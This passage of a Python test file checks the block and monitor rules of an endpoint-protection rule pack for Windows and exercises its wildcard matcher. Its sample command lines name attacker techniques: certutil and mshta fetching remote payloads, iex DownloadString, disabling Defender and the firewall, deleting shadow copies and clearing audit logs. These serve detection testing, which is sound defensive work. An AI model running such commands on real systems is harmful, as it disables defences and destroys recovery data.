    assert ("*", "p*w*sh*.exe", "*set-service*w*defend*disabled*") not in process_create_blocks
    assert ("*", "p*w*sh*.exe", "*set-service*windefend*disabled*") not in process_create_blocks
    assert ("*", "p*w*sh*.exe", "*set-service*windefend*") not in process_create_blocks
    # Round 14: service/COM-host chains missing from earlier child blocks.
    assert ("winlogon.exe", "regsvr32.exe", "*") in process_create_blocks
    assert ("services.exe", "regsvr32.exe", "*") in process_create_blocks
    assert ("*", "wmic.exe", "*process*call*create*p*w*sh*") in process_create_blocks
    assert ("*", "certutil.exe", r"*urlcache*\\*") in process_create_blocks
    assert ("*", "reg.exe", r"*delete*microsoft\windows defender*") in process_create_blocks
    for suffix in (r"\users\*", r"\windows\temp\*"):
        assert ("*", "sc.exe", "*binpath*" + suffix) in process_create_blocks
    # Office macros spawning mshta / script hosts are blocked for Word/Excel/
    # Outlook and PowerPoint; PowerPoint also joins the Office DLL-host callers.
    for caller, target in (
        ("winword.exe", "mshta.exe"), ("winword.exe", "*script.exe"),
        ("excel.exe", "mshta.exe"), ("excel.exe", "*script.exe"),
        ("outlook.exe", "mshta.exe"), ("powerpnt.exe", "mshta.exe"),
        ("powerpnt.exe", "*script.exe"), ("powerpnt.exe", "rundll32.exe"),
        ("powerpnt.exe", "regsvr32.exe"),
    ):
        assert (caller, target, "*") in process_create_blocks
    assert ("winword.exe", "wscript.exe", "*") not in process_create_blocks
    assert ("excel.exe", "wscript.exe", "*") not in process_create_blocks
    assert ("*", "mshta.exe", r"*\users\*") in process_create_blocks
    assert ("*", "mshta.exe", r"*\temp\*") in process_create_blocks
    assert ("*", "mshta.exe", r"*\programdata\*") in process_create_blocks
    # 1.23: rundll32 / script-host staging gains *\temp\* (Windows Temp and
    # per-user AppData Temp) alongside existing Public/Downloads blocks.
    assert ("*", "rundll32.exe", r"*\users\public\*") in process_create_blocks
    assert ("*", "rundll32.exe", r"*\downloads\*") in process_create_blocks
    assert ("*", "rundll32.exe", r"*\temp\*") in process_create_blocks
    assert ("*", "*script.exe", r"*\users\public\*") in process_create_blocks
    assert ("*", "*script.exe", r"*\downloads\*") in process_create_blocks
    assert ("*", "*script.exe", r"*\temp\*") in process_create_blocks
    for target in ("rundll32.exe", "*script.exe"):
        temp_rule = next(
            r for r in rules if r["type"] == "process_create" and r["action"] == "block"
            and r["target"].lower() == target and r["value"].lower() == r"*\temp\*"
        )
        assert temp_rule["caller"] == "*"
    assert not any(t in ("cscript.exe", "wscript.exe") for _, t, _ in process_create_blocks)

    def _driver_wc(pattern: str, text: str) -> bool:
        p = pattern.lower()
        t = text.lower()
        prev = [False] * (len(t) + 1)
        prev[0] = True
        for pc in p:
            cur = [False] * (len(t) + 1)
            if pc == "*":
                cur[0] = prev[0]
                for j in range(1, len(t) + 1):
                    cur[j] = prev[j] or cur[j - 1]
            else:
                for j in range(1, len(t) + 1):
                    tc = t[j - 1]
                    if prev[j - 1] and (
                        pc == "?" or pc == tc or (pc == "\\" and tc == "/")
                    ):
                        cur[j] = True
            prev = cur
        return prev[len(t)]

    # Fused process_create value rules: under 1.7.3 one-way separator matching
    # *\\* covers URL "//" as well as UNC paths, so the old URL-only rules are
    # gone without losing URL or UNC coverage.
    assert ("*", "mshta.exe", "*://*") not in process_create_blocks
    assert ("*", "mshta.exe", r"*\\*") in process_create_blocks
    assert ("*", "mshta.exe", "*http*//*") not in process_create_blocks
    assert ("*", "mshta.exe", "*script:*") in process_create_blocks
    assert ("*", "regsvr32.exe", "*?i:*://*") not in process_create_blocks
    assert ("*", "regsvr32.exe", r"*\\*") in process_create_blocks
    assert ("*", "rundll32.exe", r"*\\*") in process_create_blocks
    assert ("*", "regsvr32.exe", r"*\users\public\*") in process_create_blocks
    assert ("*", "regsvr32.exe", r"*\temp\*") in process_create_blocks
    assert _driver_wc(r"*\\*", "mshta https://evil/x.hta")
    assert _driver_wc(r"*\\*", "mshta ftp://evil/x.hta")
    assert _driver_wc(r"*\\*", r"mshta \\evil\share\a.hta")
    assert not _driver_wc(r"*\\*", r"mshta C:\Users\a\x.hta")
    assert _driver_wc(r"*\\*", "regsvr32 /i:https://x/a.sct scrobj.dll")
    assert _driver_wc(r"*\\*", r"regsvr32 \\evil\share\a.dll")
    assert not _driver_wc(r"*\\*", r"regsvr32 C:\Users\a\a.dll")
    assert _driver_wc(r"*\\*", r"rundll32 \\evil\share\a.dll,Entry")
    assert not _driver_wc(r"*\\*", r"rundll32 C:\Users\a\a.dll,Entry")
    for target in ("mshta.exe", "*script.exe", "regsvr32.exe", "schtasks.exe", "rundll32.exe"):
        patterns = {v for c, t, v in process_create_blocks if c == "*" and t == target}
        assert any(
            _driver_wc(pat, f"{target} C:\\Users\\a\\Downloads\\x")
            for pat in patterns if pat.startswith("*\\")
        ), target
    # 1.23: schtasks staging fused to *\temp\* (covers Windows Temp and user
    # AppData Temp); rundll32 gains a *\temp\* block (no longer monitor-only).
    assert ("*", "schtasks.exe", r"*\temp\*") in process_create_blocks
    assert ("*", "schtasks.exe", r"*\windows\temp\*") not in process_create_blocks
    assert ("*", "schtasks.exe", r"* /create*p*w*sh*-enc*") in process_create_blocks
    assert ("*", "schtasks.exe", "* /create*mshta*") in process_create_blocks
    assert ("*", "rundll32.exe", r"*\temp\*") in process_create_blocks
    pc_monitors = {(r["target"].lower(), r["value"].lower(), r["caller"].lower())
                   for r in rules if r["type"] == "process_create" and r["action"] == "monitor"}
    assert not any(t == "rundll32.exe" and v == r"*\windows\temp\*" for t, v, _ in pc_monitors)
    assert not any(t == "rundll32.exe" and v == r"*\temp\*" for t, v, _ in pc_monitors)
    assert ("p*w*sh*.exe", "*set-mppreference*-disable*", "*") in pc_monitors
    assert ("p*w*sh*.exe", r"*\downloads\*", "*") in pc_monitors
    assert ("p*w*sh*.exe", r"*\users\public\*", "*") in pc_monitors
    assert ("p*w*sh*.exe", r"*\windows\temp\*", "*") in pc_monitors
    assert not any(t == "powershell.exe" and v == "*downloadstring*" for t, v, _ in pc_monitors)
    assert not any(t in ("powershell.exe", "pwsh.exe") for t, _, _ in pc_monitors)
    assert ("*", "auditpol.exe", "*/clear*") in process_create_blocks
    assert ("*", "vssadmin.exe", "*delete*shadows *") in process_create_blocks
    assert not any(t == "vssadmin.exe" and v == "*delete*shadows*"
                   for _, t, v in ((r["caller"], r["target"], r["value"]) for r in rules
                                   if r["type"] == "process_create" and r["action"] == "block"))
    # 1.20: fsutil USN deletejournal was upgraded from monitor to block.
    assert ("*", "fsutil.exe", "*usn*deletejournal*") in process_create_blocks
    assert ("fsutil.exe", "*usn*deletejournal*", "*") not in pc_monitors
    assert ("wevtutil.exe", "* cl*", "*") in pc_monitors
    assert ("disk*.exe", "*", "*") in pc_monitors
    assert not any(t in ("diskshadow.exe", "diskpart.exe") for t, _, _ in pc_monitors)
    assert ("p*w*sh*.exe", "*iex*", "*") in pc_monitors
    assert ("*", "p*w*sh*.exe", "*set-netfirewallprofile*enabled*false*") in process_create_blocks
    assert ("p*w*sh*.exe", "*set-netfirewallprofile*enabled*false*", "*") not in pc_monitors
    assert not any("netfirewallprofile" in v for _, v, _ in pc_monitors)
    assert not any("net.firewallprofile" in v for _, v, _ in pc_monitors)
    assert ("*.exe", "*", "w3wp.exe") in pc_monitors
    assert not any(c == "w3wp.exe" and t != "*.exe" for t, _, c in pc_monitors)
    assert ("p*w*sh*.exe", "*mppreference*exclusion*", "*") in pc_monitors
    assert not any("add-mppreference" in v for _, v, _ in pc_monitors)
    assert ("net*.exe", "* /add*", "*") in pc_monitors
    assert not any(v in ("*user* /add*", "*localgroup*administrators* /add*")
                   for _, v, _ in pc_monitors)
    # Round 17: non-urlcache URL-capable certutil usage is monitor-only
    # (the HTTP URL-cache form is blocked above), so operators still see it.
    assert ("certutil.exe", "*://*", "*") in pc_monitors
    assert not any(t == "taskkill.exe" and "sense" in v for t, v, _ in pc_monitors)
    assert not any(t == "sc.exe" and ("wscsvc" in v or "securityhealthservice" in v)
                   for t, v, _ in pc_monitors)
    assert not any(t == "certutil.exe" and "decodehex" in v for t, v, _ in pc_monitors)
    # Re-added legacy per-user Winlogon Load/Run autostart monitor; other
    # trimmed low-value registry monitors stay out of the shipped rule pack.
    reg_monitor_keys = {(r["target"].lower(), str(r.get("value", "")).lower())
                        for r in rules if r["type"] == "registry" and r["action"] == "monitor"}
    assert (r"hku\*\software\microsoft\windows nt\currentversion\windows", "") in reg_monitor_keys
    for dropped in (
        r"hklm\software\microsoft\windows\currentversion\policies\explorer\run*",
        r"hklm\system\*controlset*\services\*\parameters",
        r"hku\*\software\microsoft\windows\currentversion\policies\system",
        r"hklm\software\policies\microsoft\windows\applocker",
        r"hklm\software\microsoft\windows defender security center*",
        r"hku\*\software\classes\clsid\*\treatas",
        r"hku\*\software\google\chrome\nativemessaginghosts*",
        r"hklm\software\microsoft\edge\nativemessaginghosts*",
    ):
        assert (dropped, "") not in reg_monitor_keys
    # 8th round: low-value monitors removed / merged into stronger rules.
    for dropped_round8 in (
        r"hklm\software\microsoft\windows nt\currentversion\appcompatflags\layers*",
        r"hklm\software\google\chrome\nativemessaginghosts*",
        r"hklm\software\microsoft\wbem\ess*",
        r"hklm\software\microsoft\wbem\cimom",
    ):
        assert (dropped_round8, "") not in reg_monitor_keys
    # 9th round: retired / merged monitors removed from the shipped rule pack.
    for dropped_round9 in (
        r"hklm\software\microsoft\windows security health*",
        r"hku\*\software\classes\ms-officecmd\shell\open\command",
    ):
        assert (dropped_round9, "") not in reg_monitor_keys
    # Round 14: low-value registry monitors retired to fund service tamper
    # blocks and higher-signal process monitors.
    for dropped_round14 in (
        r"hklm\software\policies\*\extensioninstallforcelist*",
        r"hku\*\software\classes\ms*\curver",
    ):
        assert (dropped_round14, "") not in reg_monitor_keys
    # Round 15: legacy UserInitMprLogonScript monitor retired to fund the
    # regsvr32 Users\Public block.
    assert not any("userinitmprlogonscript" in v for _, v in reg_monitor_keys)
    # 10th round: Windows key / Active Setup / Session Manager Environment
    # specific monitors folded or removed; value-specific IFEO monitors folded
    # into one whole-IFEO monitor.
    for dropped_round10 in (
        r"hklm\software\*microsoft\windows nt\currentversion\windows",
        r"hklm\software\microsoft\active setup\installed components*",
    ):
        assert (dropped_round10, "") not in reg_monitor_keys
    assert (r"hklm\system\*controlset*\control\session manager", "") not in reg_monitor_keys
    assert (r"hklm\system\*controlset*\control\session manager\environment", "") not in reg_monitor_keys
    assert (r"hklm\system\*controlset*\control\session manager*", "") in reg_monitor_keys
    ifeo_key = (r"hklm\software\*microsoft\windows nt\currentversion\image file execution options\*", "")
    assert ifeo_key in reg_monitor_keys
    assert (ifeo_key[0], "globalflag") not in reg_monitor_keys
    assert (ifeo_key[0], "verifierdlls") not in reg_monitor_keys
    assert (r"hklm\software\microsoft\windows nt\currentversion\schedule\taskcache*", "") in reg_monitor_keys
    assert (r"hklm\system\*controlset*\control\print\monitors*", "") in reg_monitor_keys
    assert (r"hklm\software\*microsoft\windows\currentversion\explorer\browser helper objects*", "") in reg_monitor_keys
    # 11th round: Startup folder redirection monitor replaces certutil decodehex.
    assert (r"\registry\*\*software\microsoft\windows\currentversion\explorer\user shell folders",
            "*startup*") in reg_monitor_keys
    assert not any(t == "certutil.exe" and v == "*-decodehex*" for t, v, _ in pc_monitors)
    # Value-specific DllName monitor retained; ServiceDll is covered by the
    # wildcard Services\* rule, so the redundant Parameters copy was dropped.
    assert (r"hklm\system\*controlset*\services\*\parameters", "servicedll") not in reg_monitor_keys
    assert (r"hklm\system\*controlset*\services\*\parameters", "dllname") in reg_monitor_keys
    assert (r"hklm\system\*controlset*\services\*", "servicedll") in reg_monitor_keys
    # Fused registry monitor patterns: one wildcard rule now covers both the
    # native and WOW6432Node / per-user variants.  _wc mirrors the driver's
    # case-insensitive wildcard matcher including 1.7.3 one-way separator
    # matching: a '\' in the rule matches '\' or '/' in the text, while a '/'
    # in the rule matches only '/'.
    def _wc(pattern: str, text: str) -> bool:
        p = pattern.lower()
        t = text.lower()
        prev = [False] * (len(t) + 1)
        prev[0] = True
        for pc in p:
            cur = [False] * (len(t) + 1)
            if pc == "*":
                cur[0] = prev[0]
                for j in range(1, len(t) + 1):
                    cur[j] = prev[j] or cur[j - 1]
            else:
                for j in range(1, len(t) + 1):
                    tc = t[j - 1]
                    if prev[j - 1] and (
                        pc == "?" or pc == tc or (pc == "\\" and tc == "/")
                    ):
                        cur[j] = True
            prev = cur
        return prev[len(t)]

    norm_reg_monitor_targets = {
        r["target"].lower() for r in normalized
        if r["type"] == ag.RULE_REGISTRY and r["action"] == ag.ACTION_MONITOR
    }
    fused_monitor_cases = [
        (r"\registry\*\*software\*microsoft\windows\currentversion\*run*",
         r"\Registry\Machine\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
         r"\Registry\Machine\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run"),
        (r"\registry\*\*software\*microsoft\windows\currentversion\*run*",
         r"\Registry\User\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run",
         r"\Registry\Machine\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Run"),
        (r"\registry\*\*software\*microsoft\windows\currentversion\*run*",
         r"\Registry\User\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run",
         r"\Registry\Machine\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnce"),
        (r"\registry\*\*classes\*clsid\*\*server32",
         r"\Registry\Machine\SOFTWARE\Classes\CLSID\{11111111-2222-3333-4444-555555555555}\InprocServer32",
         r"\Registry\Machine\SOFTWARE\Classes\WOW6432Node\CLSID\{11111111-2222-3333-4444-555555555555}\InprocServer32"),
        (r"\registry\*\*classes\*clsid\*\*server32",
         r"\Registry\User\S-1-5-21-1\Software\Classes\CLSID\{11111111-2222-3333-4444-555555555555}\InprocServer32",
         r"\Registry\Machine\SOFTWARE\Classes\CLSID\{11111111-2222-3333-4444-555555555555}\LocalServer32"),
        (r"\registry\machine\*\*firewall*",
         r"\Registry\Machine\SOFTWARE\Policies\Microsoft\WindowsFirewall\DomainProfile",
         r"\Registry\Machine\SYSTEM\ControlSet001\Services\SharedAccess\Parameters\FirewallPolicy\StandardProfile"),
        (r"\registry\machine\software\*microsoft\windows defender*",
         r"\Registry\Machine\SOFTWARE\Microsoft\Windows Defender\Exclusions",
         r"\Registry\Machine\SOFTWARE\Policies\Microsoft\Windows Defender"),
    ]
    for pattern, native_text, wow_text in fused_monitor_cases:
        assert pattern in norm_reg_monitor_targets, pattern
        assert _wc(pattern, native_text), (pattern, native_text)
        assert _wc(pattern, wow_text), (pattern, wow_text)
    assert r"\registry\user\*\software\classes\clsid\*\*server32" not in norm_reg_monitor_targets
    assert r"\registry\user\*\software\classes\ms*\curver" not in norm_reg_monitor_targets
    # W*d* fused monitor covers WinDefend, WdBoot, WdFilter and other Wd services.
    wd_pattern = r"\registry\machine\system\*controlset*\services\w*d*"
    assert wd_pattern in norm_reg_monitor_targets
    for cs in ("ControlSet001", "ControlSet002", "CurrentControlSet"):
        assert _wc(wd_pattern, fr"\Registry\Machine\SYSTEM\{cs}\Services\WinDefend")
        assert _wc(wd_pattern, fr"\Registry\Machine\SYSTEM\{cs}\Services\WdBoot")
        assert _wc(wd_pattern, fr"\Registry\Machine\SYSTEM\{cs}\Services\WdFilter")
    # WBEM wildcard fusion covers both WBEM\ESS and Wbem\CIMOM.
    wbem_pattern = r"\registry\machine\software\microsoft\wbem\*"
    assert wbem_pattern in norm_reg_monitor_targets
    assert _wc(wbem_pattern, r"\Registry\Machine\SOFTWARE\Microsoft\WBEM\ESS\Test")
    assert _wc(wbem_pattern, r"\Registry\Machine\SOFTWARE\Microsoft\Wbem\CIMOM")
    # 9th round fusions: HKU CurrentVersion *Run* covers Run and Policies\Explorer\Run;
    # native \Registry\*\*Software... covers HKLM and HKU Command Processor AutoRun;
    # Services\* ServiceDll covers both Services\X and Services\X\Parameters.
    # The fused native *Run* monitor replaces the split HKU/HKLM rules while
    # still covering per-user Run and Policies\Explorer\Run keys.
    assert r"\registry\*\*software\*microsoft\windows\currentversion\*run*" in norm_reg_monitor_targets
    assert r"\registry\user\*\software\microsoft\windows\currentversion\*run*" not in norm_reg_monitor_targets
    assert _wc(r"\registry\*\*software\*microsoft\windows\currentversion\*run*",
               r"\Registry\User\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run")
    assert _wc(r"\registry\*\*software\*microsoft\windows\currentversion\*run*",
               r"\Registry\User\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run")
    cmd_proc = r"\registry\*\*software\microsoft\command processor"
    assert cmd_proc in norm_reg_monitor_targets
    assert _wc(cmd_proc, r"\Registry\Machine\Software\Microsoft\Command Processor")
    assert _wc(cmd_proc, r"\Registry\User\S-1-5-21-1\Software\Microsoft\Command Processor")
    assert _wc(r"\registry\machine\system\*controlset*\services\*",
               r"\Registry\Machine\SYSTEM\ControlSet001\Services\Foo\Parameters")
    assert _wc(r"\registry\machine\system\*controlset*\services\*",
               r"\Registry\Machine\SYSTEM\CurrentControlSet\Services\Foo\Parameters")
    sessmgr = r"\registry\machine\system\*controlset*\control\session manager*"
    assert sessmgr in norm_reg_monitor_targets
    assert _wc(sessmgr, r"\Registry\Machine\SYSTEM\ControlSet001\Control\Session Manager\Environment")
    assert _wc(sessmgr, r"\Registry\Machine\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs")
    # PA fused patterns: basename wildcards for Sense/Spp/Search targets and
    # python* caller; exefile Shell wildcard covers Open and Runas.
    assert _wc(r"sense*.exe", "SenseIR.exe") and _wc(r"sense*.exe", "SenseCncProxy.exe")
    assert _wc(r"spp*.exe", "sppsvc.exe") and _wc(r"spp*.exe", "SppExtComObj.exe")
    assert _wc(r"search*.exe", "SearchIndexer.exe") and _wc(r"search*.exe", "SearchProtocolHost.exe")
    assert _wc(r"python*.exe", "python.exe") and _wc(r"python*.exe", "pythonw.exe")
    assert _wc(r"python*.exe", "python3.12.exe")
    norm_reg_block_targets = {
        r["target"].lower() for r in normalized
        if r["type"] == ag.RULE_REGISTRY and r["action"] == ag.ACTION_BLOCK
    }
    exefile_pattern = r"\registry\*\*software\*classes\*exefile\shell\*\command"
    assert exefile_pattern in norm_reg_block_targets
    for path in (
        r"\Registry\User\S-1-5-21-1\Software\Classes\exefile\Shell\Open\command",
        r"\Registry\User\S-1-5-21-1\Software\Classes\exefile\Shell\Runas\command",
        r"\Registry\Machine\SOFTWARE\Classes\exefile\Shell\Open\command",
        r"\Registry\Machine\SOFTWARE\WOW6432Node\Classes\exefile\Shell\Runas\command",
    ):
        assert _wc(exefile_pattern, path), path
    # PA fused Temp caller pattern matches both staging directories.
    assert _wc(r"*\temp\*", r"C:\Windows\Temp\dropper.exe")
    assert _wc(r"*\temp\*", r"C:\Users\test\AppData\Local\Temp\dropper.exe")
    thread_monitors = {(r["caller"].lower(), r["target"].lower())
                       for r in rules if r["type"] == "thread_create"}
    assert ("*\\temp\\*", "*") in thread_monitors
    assert ("*\\users\\public\\*", "*") in thread_monitors
    assert ("*\\appdata\\*", "*") in thread_monitors
    assert ("*\\downloads\\*", "*") in thread_monitors
    assert ("*", "*lsa*.exe") in thread_monitors
    assert ("*", "*winlogon.exe") in thread_monitors
    assert ("*", "*services.exe") in thread_monitors
    assert ("*", "*wininit.exe") in thread_monitors
    assert ("*", "*csrss.exe") in thread_monitors
    assert ("*", "*mp*.exe") in thread_monitors
    # Thread target basename wildcards cover sibling credential/Defender processes.
    assert _wc(r"*lsa*.exe", "lsass.exe") and _wc(r"*lsa*.exe", "lsaiso.exe")
    assert _wc(r"*mp*.exe", "MsMpEng.exe")
    assert _wc(r"*mp*.exe", "MpCmdRun.exe") and _wc(r"*mp*.exe", "MpDefenderCoreService.exe")
    # PowerShell target wildcard covers Desktop + 7 + ISE without matching
    # unrelated p...sh...exe names such as photoshop.exe / publish.exe.
    pw_pattern = r"p*w*sh*.exe"
    assert _wc(pw_pattern, "powershell.exe") and _wc(pw_pattern, "pwsh.exe")
    assert _wc(pw_pattern, "powershell_ise.exe")
    assert not _wc(pw_pattern, "photoshop.exe") and not _wc(pw_pattern, "publish.exe")
    # Sense narrow: exact MsSense.exe only; unrelated "sense" names are ignored.
    sense_pattern = r"*mssense.exe*"
    assert _wc(sense_pattern, "taskkill /f /im MsSense.exe")
    assert not _wc(sense_pattern, "taskkill /im MySenseApp.exe /f")
    assert not _wc(sense_pattern, "taskkill /im SenseHelper.exe /f")
    # certutil block covers inline/-split URL cache downloads (URL "//" is
    # matched by rule "\\" under 1.7.3) and rejects safe queries.
    cert_pattern = r"*urlcache*\\*"
    assert _wc(cert_pattern, "certutil -urlcache -f http://x/a.exe a.exe")
    assert _wc(cert_pattern, "certutil /urlcache -f http://x/a.exe a.exe")
    assert _wc(cert_pattern, "certutil -urlcache -split -f https://x/a.exe")
    assert _wc(cert_pattern, "certutil -urlcache -split -f ftp://x/a.exe")
    assert not _wc(cert_pattern, "certutil -hashfile C:\\Windows\\notepad.exe SHA256")
    # net1.exe alias covered by net*.exe without losing net.exe.
    net_pattern = r"net*.exe"
    assert _wc(net_pattern, "net.exe") and _wc(net_pattern, "net1.exe")
    # PowerShell service-cmdlet tamper patterns: only the tamper verbs match,
    # and defend* also covers Win11's "Microsoft Defender ..." display names.
    for word in ("WinDefend", "'Windows Defender Antivirus Service'",
                 "'Microsoft Defender Antivirus Service'",
                 "'Windows Defender Firewall'"):
        assert _wc(r"*stop-service*defend*",
                   f"powershell -Command Stop-Service -DisplayName {word} -Force"), word
    assert _wc(r"*stop-service*defend*", "pwsh -Command Stop-Service -Name WinDefend -Force")
    assert _wc(r"*set-service*defend*disabled*",
               "powershell -Command Set-Service -DisplayName 'Windows Defender Firewall' -StartupType Disabled")
    assert _wc(r"*set-service*disabled*defend*",
               "powershell -Command Set-Service -StartupType Disabled -DisplayName 'Windows Defender Firewall'")
    assert not _wc(r"*set-service*defend*disabled*",
                   "powershell -Command Set-Service WinDefend -StartupType Automatic")
    assert not _wc(r"*stop-service*defend*", "powershell -Command Stop-Service Spooler")
    assert not _wc(r"*stop-service*defend*", "powershell -Command Get-Service WinDefend")
    # Round 15 / 1.22: under one-way separator matching *\\* covers URL "//"
    # and UNC paths; the old URL-only mshta/regsvr32 rules were fused away.
    assert _wc(r"*\\*", "mshta https://evil/x.hta")
    assert _wc(r"*\\*", "mshta ftp://evil/x.hta")
    assert not _wc(r"*\\*", r"mshta C:\Users\a\x.hta")
    assert _wc(r"*\\*", r"mshta \\evil\share\x.hta")
    assert not _wc(r"*\\*", r"mshta C:\Users\a\x.hta")
    assert _wc(r"*\\*", 'regsvr32 /i:"ftp://x/a.sct" scrobj.dll')
    assert _wc(r"*\\*", "regsvr32 -i:https://x/a.sct scrobj.dll")
    assert not _wc(r"*\\*", r"regsvr32 /i:C:\Windows\a.scr scrobj.dll")
    # Round 16: rule backslashes also match forward-slash paths (one-way).
    assert _wc(r"*\users\*", "mshta C:/Users/Public/evil.hta")
    assert _wc(r"*\downloads\*", "powershell -File C:/Users/a/Downloads/x.ps1")
    assert _wc(r"*\windows\temp\*", "schtasks /create /tr C:/Windows/Temp/x.exe")
    assert _wc(r"*\\*", "mshta //evil/share/x.hta")
    assert _wc(r"*\\*", "regsvr32 //evil/share/x.dll")
    assert _wc(r"*\\*", "rundll32 //evil/share/x.dll,Entry")
    # One-way: a rule '/' switch never matches a path backslash.
    assert not _wc(r"*/clear*", r"auditpol /restore /file:C:\clear-backup.csv")
    assert _wc(r"*/clear*", "/clear /y")
    assert not _wc(r"*/users/public/*", r"C:\Users\Public\x")
    assert _wc(r"*stop*defend*", 'net stop "Windows Defender Antivirus Service"')
    assert _wc(r"*stop*defend*", 'net stop "Microsoft Defender Antivirus Service"')
    assert not _wc(r"*stop*defend*", "net stop Spooler")
    # Round 16: Winlogon monitor trailing wildcard covers subkeys too.
    assert _wc(r"\registry\machine\software\microsoft\windows nt\currentversion\winlogon*",
               r"\Registry\Machine\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify")
    # Round 15: Add/Set/Remove-MpPreference exclusion families are monitored.
    for cmd in ("powershell Add-MpPreference -ExclusionPath C:\\x",
                "powershell Set-MpPreference -ExclusionExtension .exe",
                "pwsh Remove-MpPreference -ExclusionProcess foo.exe"):
        assert _wc(r"*mppreference*exclusion*", cmd)
    assert not _wc(r"*mppreference*exclusion*", "powershell Get-MpPreference")
    # net /add fusion: both user and group additions still match, netstat does not.
    assert _wc(r"* /add*", "net1 user test P@ss /add")
    assert _wc(r"* /add*", "net localgroup administrators test /add")
    assert not _wc(r"* /add*", "netstat -ano")
    for disabled_cmd in (
        'powershell -Command "Set-Service -Name WinDefend -StartupType Disabled"',
        'pwsh -Command "Set-Service -StartupType Disabled -Name WinDefend"',
    ):
        assert (_wc(r"*set-service*windefend*disabled*", disabled_cmd)
                or _wc(r"*set-service*disabled*windefend*", disabled_cmd))
    # Legitimate repair/query operations must not match the tightened block.
    for safe_cmd in (
        "powershell -Command Start-Service WinDefend",
        "powershell -Command Get-Service WinDefend",
        'powershell -Command "Set-Service -Name WinDefend -StartupType Automatic"',
        'powershell -Command "Set-Service -Name WinDefend -Status Running"',
    ):
        for pat in (r"*set-service*windefend*disabled*",
                    r"*set-service*disabled*windefend*",
                    r"*set-service*windefend*stop*"):
            assert not _wc(pat, safe_cmd), (pat, safe_cmd)
    assert _wc(r"*set-service*windefend*stop*",
               'powershell -Command "Set-Service -Name WinDefend -Status Stopped"')
    # Round 14 FP fixes.
    assert _wc(r"*delete*shadows *", "vssadmin delete shadows /all /quiet")
    assert not _wc(r"*delete*shadows *", "vssadmin delete shadowstorage /for=C: /on=D:")
    assert _wc(r"*/clear*", "auditpol /clear /y")
    assert _wc(r"*/clear*", r"C:\Windows\System32\auditpol.exe /clear /y")
    assert not _wc(r"*/clear*", r'auditpol /restore /file:C:\clear-backup.csv')
    assert not _wc(r"*/clear*", "auditpol /set /subcategory:Logon /success:enable")
    # Round 14 detection fixes.
    assert _wc(r"*set-netfirewallprofile*enabled*false*",
               "Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled False")
    assert not _wc(r"*set-netfirewallprofile*enabled*false*",
                   "Set-NetFirewallProfile -Enabled True")
    assert not _wc(r"*net.firewallprofile*enabled*false*",
                   "Set-NetFirewallProfile -Enabled False")
    assert _wc(r"* cl*", "wevtutil cl Security")
    assert _wc(r"* cl*", "wevtutil clear-log Security")
    assert not _wc(r"* cl*", "wevtutil qe System /f:text")
    assert _wc(r"*iex*", "powershell -c iex (New-Object Net.WebClient).DownloadString('http://x')")
    assert not _wc(r"*iex*", "powershell -Command Get-Process")
    # WMIC process launch of PowerShell (encoded or plain) is blocked.
    wmic_pattern = r"*process*call*create*p*w*sh*"
    assert _wc(wmic_pattern, 'wmic process call create "powershell -enc SQBFAF"')
    assert _wc(wmic_pattern, 'wmic process call create "powershell.exe -NoProfile -EncodedCommand SQBFAF"')
    assert _wc(wmic_pattern, 'wmic process call create "powershell.exe -NoProfile -Command Get-Process"')
    assert _wc(wmic_pattern, 'wmic process call create "pwsh -enc SQBFAF"')
    assert _wc(wmic_pattern, "wmic process call create pwsh -NoLogo")
    assert not _wc(wmic_pattern, "wmic process call create notepad.exe")
    assert not _wc(wmic_pattern, "wmic process get name")
    usf = (r"\Registry\*\*Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders").lower()
    assert usf in norm_reg_monitor_targets
    assert _wc(usf, r"\Registry\Machine\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders")
    assert _wc(usf, r"\Registry\User\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders")
    image_monitors = {(r["target"].lower(), r["value"]) for r in rules if r["type"] == "kernel_image"}
    assert len(image_monitors) == 7
    # Round 16 fusion: "" matches both kernel and user image kinds.
    assert (r"*\users\public\*", "") in image_monitors
    assert (r"*\downloads\*", "") in image_monitors
    assert (r"*\windows\temp\*", "user") in image_monitors
    assert (r"*\temp\*", "kernel") in image_monitors
    # *\AppData\* is redundant with the broader *\Users\* kernel rule.
    assert (r"*\appdata\*", "kernel") not in image_monitors
    assert (r"*\users\*", "kernel") in image_monitors
    assert (r"*\programdata\*", "kernel") in image_monitors
    assert (r"*\users\public\*", "user") not in image_monitors
    assert (r"*\users\public\*", "kernel") not in image_monitors
    hive_targets = {
        r"\Registry\Machine\SAM*", r"\Registry\Machine\SECURITY*",
        r"\Registry\Machine\SYSTEM*", r"\Registry\*",
    }
    key_targets = {
        r"\Registry\Machine\SAM*", r"\Registry\Machine\SECURITY*",
        r"\Registry\Machine\SYSTEM*",
    }
    hive_rules = [r for r in normalized if r["type"] == ag.RULE_REGISTRY
                  and r["action"] == ag.ACTION_BLOCK and r["target"] in hive_targets]
    # Fusion: 3 hives x (save_key + replace_key + set_information_key) collapse
    # into 3 multi-operation rules; 1.23 folds 3 load_key paths into 2
    # (\Registry\* *\Temp\* and *\Users\*), five rules total.
    assert len(hive_rules) == 5
    fused_key_rules = [r for r in hive_rules if r["target"] in key_targets]
    assert len(fused_key_rules) == 3
    fused_ops = (ag.REG_OP_SAVE_KEY | ag.REG_OP_REPLACE_KEY
                 | ag.REG_OP_SET_INFORMATION_KEY)
    assert all(r["operations"] == fused_ops for r in fused_key_rules)
    assert {r["target"] for r in fused_key_rules} == key_targets
    # No standalone metadata-only or single-operation save/replace rules remain.
    assert not any(r["type"] == ag.RULE_REGISTRY and r["action"] == ag.ACTION_BLOCK
                   and r["operations"] == ag.REG_OP_SET_INFORMATION_KEY for r in normalized)
